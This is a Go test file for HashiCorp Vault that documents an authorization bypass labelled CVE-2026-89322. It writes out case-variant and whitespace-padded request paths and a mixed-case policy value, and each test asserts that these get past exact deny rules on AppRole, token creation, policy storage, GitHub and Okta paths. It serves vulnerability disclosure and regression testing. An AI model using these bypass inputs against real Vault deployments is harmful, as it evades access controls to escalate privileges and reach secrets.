package vault

import (
	"testing"

	"github.com/hashicorp/vault/helper/namespace"
	"github.com/hashicorp/vault/sdk/logical"
)

// TestIndependent_ACL_AppRoleRolePath_CaseBypass documents CVE-2026-89322:
// ACL evaluates the caller-supplied path casing, while AppRole (and similar
// auth backends) resolve the role name case-insensitively. A more-specific
// deny on the canonical lowercase path is skipped when the same resource is
// requested with alternate casing, while a broader allow still matches.
func TestIndependent_ACL_AppRoleRolePath_CaseBypass(t *testing.T) {
	policy, err := ParseACLPolicy(namespace.RootNamespace, `
path "auth/approle/role/+/role-id" {
  capabilities = ["read"]
}
path "auth/approle/role/+/secret-id" {
  capabilities = ["update", "create"]
}
path "auth/approle/role/privileged/role-id" {
  capabilities = ["deny"]
}
path "auth/approle/role/privileged/secret-id" {
  capabilities = ["deny"]
}
`)
	if err != nil {
		t.Fatalf("ParseACLPolicy: %v", err)
	}

	acl, err := NewACL(namespace.RootContext(nil), []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.RootContext(nil)

	// Canonical lowercase path is denied as intended.
	denied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ReadOperation,
		Path:      "auth/approle/role/privileged/role-id",
	}, false)
	if denied.Allowed {
		t.Fatal("expected deny on canonical privileged role-id path")
	}

	// Alternate casing evades the exact deny while still matching the wildcard allow.
	bypassed := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.ReadOperation,
		Path:      "auth/approle/role/Privileged/role-id",
	}, false)
	if !bypassed.Allowed {
		t.Fatal("expected allow on case-variant privileged role-id path (ACL/backend mismatch)")
	}

	secretDenied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/approle/role/privileged/secret-id",
	}, false)
	if secretDenied.Allowed {
		t.Fatal("expected deny on canonical privileged secret-id path")
	}

	secretBypass := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/approle/role/PRIVILEGED/secret-id",
	}, false)
	if !secretBypass.Allowed {
		t.Fatal("expected allow on case-variant privileged secret-id path")
	}
}

// TestIndependent_ACL_DeniedParameters_PolicyCaseBypass shows that
// denied_parameters policy-name values are matched case-sensitively against the
// raw request string, while token creation SanitizePolicies() lowercases before
// assignment — so a case variant bypasses the parameter deny.
func TestIndependent_ACL_DeniedParameters_PolicyCaseBypass(t *testing.T) {
	policy, err := ParseACLPolicy(namespace.RootNamespace, `
path "auth/token/create" {
  capabilities = ["update", "create"]
  denied_parameters = {
    policies = ["high-priv"]
  }
}
`)
	if err != nil {
		t.Fatalf("ParseACLPolicy: %v", err)
	}

	acl, err := NewACL(namespace.RootContext(nil), []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.RootContext(nil)

	// String form (CLI / form encoding) matches denied value exactly → deny.
	blocked := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/token/create",
		Data: map[string]interface{}{
			"policies": "high-priv",
		},
	}, false)
	if blocked.Allowed {
		t.Fatal("expected deny when policies string exactly matches denied_parameters value")
	}

	// Case-sensitive GlobbedStringsMatch: "High-Priv" != "high-priv"
	allowed := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/token/create",
		Data: map[string]interface{}{
			"policies": "High-Priv",
		},
	}, false)
	if !allowed.Allowed {
		t.Fatal("expected allow when denied policy name differs only by case")
	}
}

// TestIndependent_ACL_PolicyStorePath_CaseWhitespaceBypass: policy store
// lowercases + trims names (policy_store.go sanitizeName) while ACL uses the
// raw path segment — a mixed-case or whitespace-padded name evades an exact deny.
func TestIndependent_ACL_PolicyStorePath_CaseWhitespaceBypass(t *testing.T) {
	policy, err := ParseACLPolicy(namespace.RootNamespace, `
path "sys/policies/acl/*" {
  capabilities = ["create", "update", "read"]
}
path "sys/policies/acl/break-glass" {
  capabilities = ["deny"]
}
`)
	if err != nil {
		t.Fatalf("ParseACLPolicy: %v", err)
	}

	acl, err := NewACL(namespace.RootContext(nil), []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.RootContext(nil)

	denied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "sys/policies/acl/break-glass",
	}, false)
	if denied.Allowed {
		t.Fatal("expected deny on canonical policy path")
	}

	caseBypass := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "sys/policies/acl/Break-Glass",
	}, false)
	if !caseBypass.Allowed {
		t.Fatal("expected allow on case-variant policy path")
	}

	// Leading/trailing whitespace in the name segment (URL-decoded) also misses deny.
	wsBypass := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "sys/policies/acl/ break-glass ",
	}, false)
	if !wsBypass.Allowed {
		t.Fatal("expected allow on whitespace-padded policy path")
	}

	ps := &PolicyStore{}
	if ps.sanitizeName("Break-Glass") != "break-glass" {
		t.Fatalf("sanitizeName(Break-Glass)=%q", ps.sanitizeName("Break-Glass"))
	}
	if ps.sanitizeName(" break-glass ") != "break-glass" {
		t.Fatalf("sanitizeName( padded )=%q", ps.sanitizeName(" break-glass "))
	}
}

// TestIndependent_ACL_GitHubMapPath_CaseBypass: GitHub PolicyMap stores keys
// lowercased (CaseSensitive=false) while ACL uses the request path as supplied.
func TestIndependent_ACL_GitHubMapPath_CaseBypass(t *testing.T) {
	policy, err := ParseACLPolicy(namespace.RootNamespace, `
path "auth/github/map/teams/*" {
  capabilities = ["create", "update", "read"]
}
path "auth/github/map/teams/admins" {
  capabilities = ["deny"]
}
`)
	if err != nil {
		t.Fatalf("ParseACLPolicy: %v", err)
	}

	acl, err := NewACL(namespace.RootContext(nil), []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.RootContext(nil)

	denied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/github/map/teams/admins",
	}, false)
	if denied.Allowed {
		t.Fatal("expected deny on canonical github team mapping")
	}

	bypassed := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/github/map/teams/Admins",
	}, false)
	if !bypassed.Allowed {
		t.Fatal("expected allow on case-variant github team mapping path")
	}
}

// TestIndependent_ACL_OktaGroupPath_CaseBypass: Okta Group() resolves names
// case-insensitively, so a case-variant path updates the same group entry.
func TestIndependent_ACL_OktaGroupPath_CaseBypass(t *testing.T) {
	policy, err := ParseACLPolicy(namespace.RootNamespace, `
path "auth/okta/groups/*" {
  capabilities = ["create", "update", "read"]
}
path "auth/okta/groups/vault-admins" {
  capabilities = ["deny"]
}
`)
	if err != nil {
		t.Fatalf("ParseACLPolicy: %v", err)
	}

	acl, err := NewACL(namespace.RootContext(nil), []*Policy{policy})
	if err != nil {
		t.Fatal(err)
	}
	ctx := namespace.RootContext(nil)

	denied := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/okta/groups/vault-admins",
	}, false)
	if denied.Allowed {
		t.Fatal("expected deny on canonical okta group path")
	}

	bypassed := acl.AllowOperation(ctx, &logical.Request{
		Operation: logical.UpdateOperation,
		Path:      "auth/okta/groups/Vault-Admins",
	}, false)
	if !bypassed.Allowed {
		t.Fatal("expected allow on case-variant okta group path")
	}
}
